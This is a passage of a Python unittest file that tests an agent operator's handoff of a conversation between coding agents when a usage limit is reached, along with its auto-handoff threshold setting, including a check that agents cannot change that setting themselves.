        self.helper._refuse(self.request("allow_once", "allow_always", title="Delete it"))
        self.assertEqual(self.helper.client.calls, ["cancel"])
        self.assertIn("Delete it", self.owner.notes[0])

    def test_a_request_the_program_ended_on_does_not_break_the_refusal(self):
        class Gone(self.Stub):
            def answer_permission(self, ident, option):
                raise acp.AcpError("the agent's program ended")

            def cancel(self):
                raise acp.AcpError("the agent's program ended")

        self.helper.client = Gone()
        self.helper._refuse(self.request("reject_once"))
        self.helper._refuse(self.request("allow_once"))
        self.assertEqual(len(self.owner.notes), 2)

    def test_done_closes_the_session_ends_the_program_and_clears_the_pid_fields_of_the_lane(self):
        self.helper._done()
        self.assertEqual(self.helper.client.calls, ["close_session", "close"])
        self.assertTrue(self.helper.stopping.is_set())
        entry = self.owner.record.get("demo")
        self.assertEqual((entry["pid"], entry["pid_start"], entry["state"]), (None, None, "running"))

    def test_done_with_no_program_started_still_clears_the_pid_fields(self):
        self.helper.client = None
        self.helper._done()
        self.assertEqual((self.owner.record.get("demo")["pid"], self.owner.record.get("demo")["pid_start"]),
                         (None, None))


class Elsewhere(unittest.TestCase):
    """Lanes._elsewhere_doc, which switch_off calls once the old agent's switch doc turn ended in its plan's
    usage-limit error: the old agent ended, its conversation read back and the doc written by two helpers
    (lanes._Helper), scripted here so that no program starts. The step is on the old agent's listen thread, with its
    settling lock held; a test calls it as switch_off does."""

    class Gone(Client):
        """The old agent's client: it is asked to close its session and ended."""

        def __init__(self):
            super().__init__()
            self.calls = []

        def close_session(self):
            self.calls.append("close_session")

        def close(self, *more, **named):
            self.calls.append("close")

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="operator-handoff-elsewhere-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.folder = self.root / "operator"
        self.folder.mkdir(mode=0o700)
        self.notes = []
        self.project = self.root / "demo"
        self.project.mkdir()
        self.skill = self.root / "SKILL.md"
        self.skill.write_text("A stand-in for Facilitator's handoff instructions.\n")
        for patch in (mock.patch.object(lanes, "now", lambda: LATER),):
            patch.start()
            self.addCleanup(patch.stop)
        self.lanes = lanes.Lanes(self.folder, "http://127.0.0.1:9", self.root / "agent.key", home=str(self.root),
                                 table={"claude": {"label": "Claude Code", "plan": "Claude", "limit_error": "claude"},
                                        "codex": {"label": "Codex", "plan": "ChatGPT", "limit_error": "codex"}},
                                 note=self.notes.append)
        self.lanes.setting = "gpt-6-astra"          # the setting asks for Codex, which this conversation is not on
        self.lanes.handoff_instructions = str(self.skill)
        self.handoffs, _ = lanes.handoff_folder(self.folder, "demo", "Demo", LATER)
        self.partial = Path(self.handoffs) / "handoff-partial.md"
        self.before = {"stage": "due", "since": 5, "doc": None, "tries": 2}
        self.during = {"stage": "writing", "since": 7, "doc": str(self.partial), "tries": 1, "switch": "codex",
                       "before": self.before}
        self.lanes.record.put({"lane": "demo", "name": "haiku-default-irm-06-1", "agent": "claude", "model": "Haiku 5.5",
                               "folder": str(self.project), "session": "s1", "state": "running", "introduced": True,
                               "follows": "", "usage": None, "working": [], "handoff": dict(self.during)})
        self.mine = lanes.Orchestrator(self.lanes, "demo", "claude", "haiku-default-irm-06-1", "", str(self.project), "Demo")
        self.mine.client, self.mine._follows, self.mine.handoffs = self.Gone(), "", self.handoffs
        self.lanes._running["demo"] = self.mine
        self.events, self.seen, self.helpers, self.answered = [], [], [], []
        self.doc = Path(self.handoffs) / "handoff-new.md"
        self.lanes._answer_refusal = lambda lane, refused: self.answered.append((lane, str(refused), refused.kind))
        test = self

        class Scripted:
            """What lanes._Helper is while the tests run: it starts no program and answers as the test says."""

            def __init__(self, owner, lane, agent, name, model, folder, project):
                self.owner, self.lane, self.agent, self.folder, self.project = owner, lane, agent, folder, project
                self.stopping, self.failed, self.client = threading.Event(), None, None
                test.helpers.append(self)

            def end(self, state=None):
                self.stopping.set()

            def read_back(self, entry, path):
                test.events.append(("read_back", self.agent, entry["session"], path))
                test.seen.append(test.observe(self))
                return test.reads(self, entry, path)

            def write_doc(self, old, transcript, size, lines, words, partial):
                test.events.append(("write_doc", self.agent, old["name"], transcript, size, lines, words, partial))
                test.seen.append(test.observe(self))
                return test.writes(self, old, transcript)

        patch = mock.patch.object(lanes, "_Helper", Scripted)
        patch.start()
        self.addCleanup(patch.stop)
        self.reads = self.reads_back
        self.writes = self.writes_doc

    def reads_back(self, helper, entry, path):
        Path(path).write_text("the conversation\n")
        return 17, 1, None

    def writes_doc(self, helper, old, transcript):
        self.doc.write_text(DOC)
        self.doc.chmod(0o644)
        return "kept", str(self.doc), DOC

    def observe(self, helper):
        """What the lane looks like while a helper works: held, and the old agent ended."""
        try:
            self.lanes.stop("demo")
            stopped = None
        except lanes.Refusal as refused:
            stopped = str(refused)
        entry = self.lanes.record.get("demo")
        return {"elsewhere": "demo" in self.lanes._elsewhere, "loading": self.lanes._loading.get("demo") is helper,
                "running": list(self.lanes._running), "quiet": self.lanes.nothing_running(),
                "fresh": self.lanes.start_fresh("demo", "a text"), "stop": stopped,
                "want": self.lanes.want([{"lane": "demo", "folder": str(self.project), "project": "Demo",
                                          "since": time.time(), "trusted": True}]),
                "state": entry["state"], "marks": entry["handoff"], "closed": list(self.mine.client.calls)}

    def switch(self, words="You've hit your limit \u00b7 resets 3pm"):
        """The old agent's switch doc turn ended in its usage-limit error: what switch_off does next."""
        self.mine._settling.acquire()
        try:
            return self.lanes._elsewhere_doc(self.mine, "codex", words)
        finally:
            self.mine._settling.release()

    def record(self):
        return self.lanes.record.get("demo")

    # -- the doc is kept
    def test_a_doc_the_separate_agent_kept_marks_the_new_conversation_and_ends_the_old_agent_for_it(self):
        self.partial.write_text("PARTIAL")
        self.assertTrue(self.switch())
        path = self.events[0][3]
        self.assertEqual(Path(path).parent, Path(self.handoffs))
        self.assertTrue(Path(path).name.startswith("conversation-haiku-default-irm-06-1-"), path)
        self.assertEqual(self.events, [("read_back", "claude", "s1", path),
                                       ("write_doc", "codex", "haiku-default-irm-06-1", path, 17, 1,
                                        "You've hit your limit \u00b7 resets 3pm", str(self.partial))])
        first, second = self.seen
        for seen in self.seen:
            # while a helper works the lane is held in all four places, and the old agent is gone
            self.assertEqual((seen["elsewhere"], seen["loading"], seen["running"], seen["quiet"], seen["fresh"],
                              seen["want"], seen["state"], seen["closed"]),
                             (True, True, [], False, False, [], "off", ["close_session", "close"]))
            self.assertIn("still starting", seen["stop"])
            self.assertEqual((seen["marks"]["stage"], seen["marks"]["by"], seen["marks"]["read_back"],
                              seen["marks"]["before"]), ("writing", "codex", path, self.before))
        # the two helpers are the old agent's and the other agent's
        self.assertEqual([h.agent for h in self.helpers], ["claude", "codex"])
        # kept: the mark for the next start, the handoff at fresh due, the transcript and the hold gone
        record = self.record()
        self.assertEqual(record["handoff"], {"stage": "fresh due", "since": int(lanes.now()), "doc": str(self.doc),
                                             "tries": 1})
        self.assertEqual((record["fresh"]["doc"], record["state"]), (str(self.doc), "off"))
        self.assertEqual(self.lanes._fresh_texts["demo"], DOC)
        self.assertFalse(os.path.lexists(path))
        self.assertEqual((self.lanes._elsewhere, self.lanes._loading, self.lanes._running, self.lanes._held_off),
                         (set(), {}, {}, {}))
        self.assertEqual(stat.S_IMODE(self.doc.stat().st_mode), 0o600)
        self.assertEqual([l for l in (Path(self.handoffs) / "handover.md").read_text().splitlines()
                          if l.startswith("- [[")], ["- [[handoff-new]]"])
        self.assertEqual(self.answered, [])
        self.assertTrue(self.lanes.nothing_running())

    def test_a_partial_doc_that_is_missing_or_empty_is_not_named(self):
        for fill in (None, ""):
            with self.subTest(fill):
                self.setUp()
                if fill is not None:
                    self.partial.write_text(fill)
                self.assertTrue(self.switch())
                self.assertIsNone(self.events[1][7])

    def test_a_doc_kept_while_the_operator_ends_is_still_marked_so_it_is_never_lost(self):
        def writes(helper, old, transcript):
            self.lanes._closing.set()
            return self.writes_doc(helper, old, transcript)
        self.writes = writes
        self.assertTrue(self.switch())
        self.assertEqual(self.record()["handoff"]["stage"], "fresh due")
        self.assertEqual(self.lanes._fresh_texts["demo"], DOC)

    # -- it is not kept
    def test_a_conversation_that_could_not_be_read_back_puts_the_handoff_back_and_starts_no_separate_agent(self):
        self.reads = lambda helper, entry, path: (None, None, "its agent offers no session/load")
        self.assertTrue(self.switch())
        self.assertEqual([e[0] for e in self.events], ["read_back"])
        record = self.record()
        self.assertEqual((record["handoff"], record["no_doc_for"], record["state"]), (self.before, "gpt-6-astra", "off"))
        self.assertTrue(any("its agent offers no session/load" in n and "the other agent starts with no doc" in n
                            for n in self.notes), self.notes)
        self.assertEqual((self.lanes._elsewhere, self.lanes._loading, self.answered), (set(), {}, []))
        self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])

    def test_a_separate_agent_that_failed_puts_the_handoff_back_and_records_the_setting(self):
        self.writes = lambda helper, old, transcript: ("failed", "no file was written at the path its turn named")
        self.assertTrue(self.switch())
        record = self.record()
        self.assertEqual((record["handoff"], record["no_doc_for"], record.get("fresh")),
                         (self.before, "gpt-6-astra", None))
        self.assertTrue(any("no file was written at the path its turn named" in n
                            and "the other agent starts with no doc" in n for n in self.notes), self.notes)
        self.assertEqual((self.lanes._elsewhere, self.lanes._loading, self.answered), (set(), {}, []))
        self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])        # the conversation file is gone

    def test_with_both_plans_out_the_waiting_card_is_answered_once_and_the_old_conversation_is_kept(self):
        self.writes = lambda helper, old, transcript: ("out", "You've hit your usage limit.")
        self.assertTrue(self.switch())
        record = self.record()
        self.assertEqual((record["handoff"], record.get("no_doc_for"), record.get("fresh"), record["session"],
                          record["state"]), (self.before, None, None, "s1", "off"))
        words = lanes.cards.both_plans_out("Claude", "ChatGPT", "Codex")
        self.assertEqual(self.answered, [("demo", words, "limit")])
        # the same card is not tried again: nothing starts for a message no newer than now
        self.assertEqual(self.lanes._held_off["demo"], LATER)
        self.assertEqual(self.lanes.want([{"lane": "demo", "folder": str(self.project), "project": "Demo",
                                           "since": LATER - 5, "trusted": True}]), [])
        self.assertEqual((self.lanes._elsewhere, self.lanes._loading), (set(), {}))
        self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])

    def test_both_plans_out_for_codex_names_the_plans_in_the_other_order(self):
        self.lanes.record.update("demo", agent="codex", handoff={**self.during, "switch": "claude"})
        self.lanes.setting = ""
        self.mine.agent = "codex"
        self.writes = lambda helper, old, transcript: ("out", "You've hit your limit")
        self.mine._settling.acquire()
        self.assertTrue(self.lanes._elsewhere_doc(self.mine, "claude", "You've hit your usage limit."))
        self.assertEqual(self.answered, [("demo", lanes.cards.both_plans_out("ChatGPT", "Claude", "Claude Code"),
                                          "limit")])

    def test_an_operator_that_ends_meanwhile_posts_nothing_and_keeps_the_record_writing(self):
        def writes(helper, old, transcript):
            self.lanes._closing.set()
            return "out", "You've hit your usage limit."
        self.writes = writes
        self.assertTrue(self.switch())
        record = self.record()
        self.assertEqual((record["handoff"]["stage"], record["handoff"]["by"], record["state"]), ("writing", "codex",
                                                                                                  "off"))
        self.assertEqual((self.answered, self.lanes._held_off, self.lanes._elsewhere), ([], {}, set()))
        self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])        # removed all the same
        for why in (("failed", "its program ended"), None):
            with self.subTest(why):
                self.setUp()
                def stopped(helper, old, transcript, why=why):
                    self.lanes._closing.set()
                    return why
                self.writes = stopped
                self.assertTrue(self.switch())
                self.assertEqual(self.record()["handoff"]["stage"], "writing")
                self.assertNotIn("no_doc_for", self.record())
                self.assertEqual(self.answered, [])

    def test_an_operator_that_ends_after_the_read_back_starts_no_separate_agent(self):
        def reads(helper, entry, path):
            self.lanes._closing.set()
            Path(path).write_text("the conversation\n")
            return 17, 1, None
        self.reads = reads
        self.assertTrue(self.switch())
        self.assertEqual([h.agent for h in self.helpers], ["claude"])
        self.assertEqual(self.record()["handoff"]["stage"], "writing")
        self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])

    def test_a_helper_that_breaks_is_a_failure_like_any_and_leaves_nothing_held(self):
        for step in ("reads", "writes"):
            with self.subTest(step):
                self.setUp()

                def breaks(*more):
                    raise RuntimeError("broke")
                setattr(self, step, breaks)
                self.assertTrue(self.switch())
                record = self.record()
                self.assertEqual((record["handoff"], record["no_doc_for"]), (self.before, "gpt-6-astra"))
                self.assertTrue(any("unexpected RuntimeError" in n and "the other agent starts with no doc" in n
                                    for n in self.notes), self.notes)
                self.assertEqual((self.lanes._elsewhere, self.lanes._loading, self.answered), (set(), {}, []))
                self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])

    # -- the hold
    def test_a_lane_a_separate_agent_writes_for_is_not_started_not_quiet_not_ended_for_a_doc_and_not_stopped(self):
        self.assertEqual(self.lanes._elsewhere, set())
        self.lanes._running.clear()
        self.lanes._elsewhere.add("demo")
        wanted = [{"lane": "demo", "folder": str(self.project), "project": "Demo", "since": time.time(),
                   "trusted": True}]
        self.assertEqual(self.lanes.want(wanted), [])
        self.assertFalse(self.lanes.nothing_running())
        self.assertFalse(self.lanes.start_fresh("demo", "a text"))
        with self.assertRaises(lanes.Refusal):
            self.lanes.stop("demo")
        with self.assertRaises(lanes.Refusal):
            self.lanes.start("demo", "claude", "", "", str(self.project), "Demo")
        self.lanes._elsewhere.discard("demo")
        self.assertTrue(self.lanes.nothing_running())

    def test_a_separate_agent_on_one_lane_makes_the_operator_not_quiet_and_holds_no_other_lane(self):
        self.lanes._running.clear()
        self.lanes._elsewhere.add("other")
        self.assertTrue(not self.lanes.nothing_running())        # quiet.json says the operator is busy, any lane's
        with self.assertRaises(lanes.Refusal) as said:
            self.lanes.stop("demo")
        self.assertNotIn("still starting", str(said.exception))   # this lane is not the one held: it has no agent

    def test_nothing_happens_for_an_agent_that_is_not_the_lanes_running_one_or_is_ending(self):
        self.mine._settling.acquire()
        self.lanes._running["demo"] = object()
        self.assertFalse(self.lanes._elsewhere_doc(self.mine, "codex", "words"))
        self.assertEqual((self.events, self.lanes._elsewhere, self.mine.client.calls), ([], set(), []))
        self.lanes._running["demo"] = self.mine
        self.mine.stopping.set()
        self.assertFalse(self.lanes._elsewhere_doc(self.mine, "codex", "words"))
        self.assertEqual((self.events, self.record()["handoff"], self.mine.client.calls), ([], self.during, []))

    def test_the_transcript_is_removed_even_when_the_helper_leaves_a_file_and_raises_no_line(self):
        def reads(helper, entry, path):
            Path(path).write_text("half")
            return None, None, "the conversation file could not be written (No space left on device)"
        self.reads = reads
        self.assertTrue(self.switch())
        self.assertEqual(list(Path(self.handoffs).glob("conversation-*")), [])
        self.assertTrue(any("No space left on device" in n for n in self.notes), self.notes)

    # -- the operator ends before a helper's program is there
    def test_a_helper_the_operator_ended_before_or_while_its_program_started_sends_it_nothing_and_leaves_none(self):
        """close_all can end a helper _helper has just held in _loading before _open made its client, which end()
        then cannot reach, or while the client starts. The program is never started, or is ended at once, and
        nothing is sent to it: write_doc and read_back say the operator ended."""
        calls = []

        class Program:
            """The client the helper's _open makes: what is asked of it, in order. close_all may land in start,
            before the program is there; anything sent to it after that is refused, as a closed program's is."""
            pgid = session_id = None
            capabilities = {"loadSession": True}

            def __init__(self, during):
                self.during = during

            def start(self):
                self.during()
                calls.append("start")

            def close(self, *more, **named):
                calls.append("close")

            def close_session(self):
                calls.append("close_session")

            def started_at(self):
                return None

            def __getattr__(self, name):
                def sent(*more, **named):
                    calls.append(name)
                    raise acp.AcpError("sent to a program the operator ended")
                return sent

        for when in ("before", "while"):
            for step in ("write_doc", "read_back"):
                with self.subTest(when=when, step=step):
                    self.setUp()
                    del calls[:]
                    during = self.lanes.close_all if when == "while" else (lambda: None)
                    with mock.patch.object(HELPER, "_launch", lambda helper, table, start=None: (["not-started"], {})), \
                            mock.patch.object(HELPER, "_client", lambda helper, argv, env: Program(during)), \
                            mock.patch.object(lanes, "_Helper", HELPER):
                        helper = self.lanes._helper(self.mine, "codex")
                        self.assertIs(self.lanes._loading.get("demo"), helper)
                        if when == "before":
                            self.lanes.close_all()
                        if step == "write_doc":
                            outcome = helper.write_doc(self.record(), str(self.handoffs) + "/conversation.txt", 17,
                                                       1, "You've hit your limit", None)
                            self.assertIsNone(outcome)
                        else:
                            path = Path(self.handoffs) / "conversation-haiku-default-irm-06-1.txt"
                            size, lines, why = helper.read_back(self.record(), str(path))
                            self.assertEqual((size, lines), (None, None))
                            self.assertIn("the operator ended first", why)
                            self.assertFalse(path.exists())
                    sent = [c for c in calls if c not in ("start", "close", "close_session")]
                    self.assertEqual(sent, [], calls)
                    if "start" in calls:        # started before it could be stopped: ended at once, after it
                        self.assertIn("close", calls[calls.index("start"):], calls)
                    self.assertEqual(when == "before", "start" not in calls, calls)
                    entry = self.record()
                    self.assertEqual((entry["pid"], entry["pid_start"]), (None, None))


# -- the setting: on the board, and in the operator's poll ------------------------------

class Setting(unittest.TestCase):
    """The threshold as Settings saves it, on the board with its lock on, and as
    the operator hears it in its poll's answer."""

    @classmethod
    def setUpClass(cls):
        cls.root = Path(tempfile.mkdtemp(prefix="operator-handoff-setting-", dir="/tmp")).resolve()
        os.environ["FACILITATOR_TEST_LOCK"] = "1"
        cls.board = WindowBoard(cls.root)
        assert cls.board.port != 8877
        try:
            cls.board.start()
            cls.folder = cls.board.data / "operator"
            cls.folder.mkdir(mode=0o700)
            (cls.folder / "mac.json").write_text(json.dumps({"board": cls.board.base, "key": str(cls.board.key_file)}))
            cls.notes = []
            cls.lanes = lanes.Lanes(cls.folder, cls.board.base, cls.board.key_file, table={},
                                    home=str(cls.board.home), note=cls.notes.append)
            agent_operator.FOLDER = cls.folder
            cls.stopping = threading.Event()
            cls.thread = threading.Thread(target=agent_operator.run, args=(agent_operator.record(), cls.lanes,
                                                                           cls.stopping), daemon=True)
            cls.thread.start()
            assert until(lambda: cls.lanes.handoff_percent is not None, 30), "the operator heard no poll answer"
        except BaseException:
            cls.tearDownClass()
            raise

    @classmethod
    def tearDownClass(cls):
        if getattr(cls, "stopping", None) is not None:
            cls.stopping.set()
            cls.thread.join(30)
        agent_operator.FOLDER = None
        cls.board.stop()
        os.environ.pop("FACILITATOR_TEST_LOCK", None)
        shutil.rmtree(cls.root, ignore_errors=True)
        if SERVER.get("logs"):
            shutil.rmtree(SERVER["logs"], ignore_errors=True)

    def values(self):
        status, said = self.board.call("GET", "/settings", page=True)
        self.assertEqual(status, 200)
        return said["values"]

    def save(self, value):
        """The threshold saved as the board's window saves it, put back afterwards."""
        status, said = self.board.call("POST", "/settings", json.dumps({"autohandoff": value}), page=True)
        self.assertEqual(status, 200, said)
        self.addCleanup(self.board.call, "POST", "/settings", json.dumps({"autohandoff": None}), page=True)
        return said

    def test_any_whole_percent_from_10_to_80_is_a_threshold_and_anything_else_the_default(self):
        self.assertEqual((agent_names.HANDOFF_LOWEST, agent_names.HANDOFF_HIGHEST), (10, 80))
        for value, percent in (("10", 10), ("010", 10), ("56", 56), ("80", 80), (10, 10), (56, 56), (80, 80),
                               ("9", 33), ("81", 33), (9, 33), (81, 33), ("1", 33), ("7", 33), ("07", 33), ("99", 33),
                               (1, 33), (99, 33),
                               ("0", 33), ("100", 33), ("150", 33), (0, 33), (100, 33), (-5, 33), ("-5", 33),
                               ("7.5", 33), (7.5, 33), (33.0, 33), ("", 33), (" 50", 33), ("abc", 33),
                               (None, 33), (True, 33)):
            with self.subTest(value=value):
                self.assertEqual(agent_names.handoff_percent(value), percent)

    def test_the_default_is_33_percent_of_the_window(self):
        self.assertEqual(agent_names.HANDOFF_DEFAULT, 33)
        self.assertNotIn("autohandoff", self.values())
        self.assertTrue(until(lambda: self.lanes.handoff_percent == 33, 20), self.notes[-5:])

    def test_the_threshold_is_kept_as_a_board_setting_and_reaches_the_operator_at_once(self):
        said = self.save("50")
        self.assertEqual(said["values"]["autohandoff"], "50")
        self.assertTrue(until(lambda: self.lanes.handoff_percent == 50, 20), self.notes[-5:])
        self.save("80")
        self.assertTrue(until(lambda: self.lanes.handoff_percent == 80, 20), self.notes[-5:])
        # any whole percent from 10 to 80 is followed
        self.save("33")
        self.assertTrue(until(lambda: self.lanes.handoff_percent == 33, 20), self.notes[-5:])
        # a value outside the range is kept as it is, and the operator hears the default
        self.save("150")
        self.assertEqual(self.values()["autohandoff"], "150")
        self.assertTrue(until(lambda: self.lanes.handoff_percent == 33, 20), self.notes[-5:])

    def test_an_agents_call_naming_the_threshold_is_refused_and_changes_nothing(self):
        self.save("45")
        before = self.values()
        for changes in ({"autohandoff": "80"}, {"autohandoff": None}, {"autohandoff": "80", "expletives": "1"}):
            with self.subTest(changes=changes):
                status, said = self.board.call("POST", "/settings", json.dumps(changes))
                self.assertEqual(status, 403, said)
                self.assertEqual(said["error"], "the board's pages choose the auto-handoff threshold, not an agent")
                self.assertEqual(self.values(), before)

    def test_the_signed_in_phone_saves_the_threshold(self):
        import bridge_auth
        auth = self.board.data / "bridge-auth.json"
        with mock.patch.object(bridge_auth, "AUTH_FILE", auth), \
                mock.patch.object(bridge_auth, "LOCK_FILE", auth.with_suffix(".lock")):
            bridge_auth.set_password("Fixture-Bridge-7")
            verdict, token = bridge_auth.login("Fixture-Bridge-7")
        self.assertEqual(verdict, "ok")
        self.addCleanup(self.board.call, "POST", "/settings", json.dumps({"autohandoff": None}), page=True)
        phone = "http://127.0.0.1:%d" % (self.board.port + 1)
        request = urllib.request.Request(phone + "/settings", method="POST",
                                         data=json.dumps({"autohandoff": "55"}).encode(),
                                         headers={"Cookie": "%s=%s" % (bridge_auth.COOKIE, token),
                                                  "Origin": phone, "Sec-Fetch-Site": "same-origin"})
        with urllib.request.build_opener(urllib.request.ProxyHandler({})).open(request, timeout=30) as r:
            self.assertEqual((r.status, json.load(r)["values"]["autohandoff"]), (200, "55"))
        self.assertTrue(until(lambda: self.lanes.handoff_percent == 55, 20), self.notes[-5:])

    def test_a_paired_servers_poll_answer_carries_the_same_threshold(self):
        board = server()
        for saved, sent in (({"autohandoff": "45"}, 45), ({"autohandoff": "33"}, 33), ({"autohandoff": "10"}, 10),
                            ({"autohandoff": "80"}, 80), ({"autohandoff": "9"}, 33), ({"autohandoff": "81"}, 33),
                            ({"autohandoff": "1"}, 33), ({"autohandoff": "99"}, 33), ({"autohandoff": "0"}, 33),
                            ({"autohandoff": "100"}, 33), ({}, 33)):
            with self.subTest(saved=saved), \
                    mock.patch.object(board, "_settings", {"rev": 1, "values": saved, "spotify": {}}):
                self.assertEqual(board._handoff_now(), sent)
                self.assertEqual(board._RemoteBoard().handoff_percent(), sent)


if __name__ == "__main__":
    unittest.main()
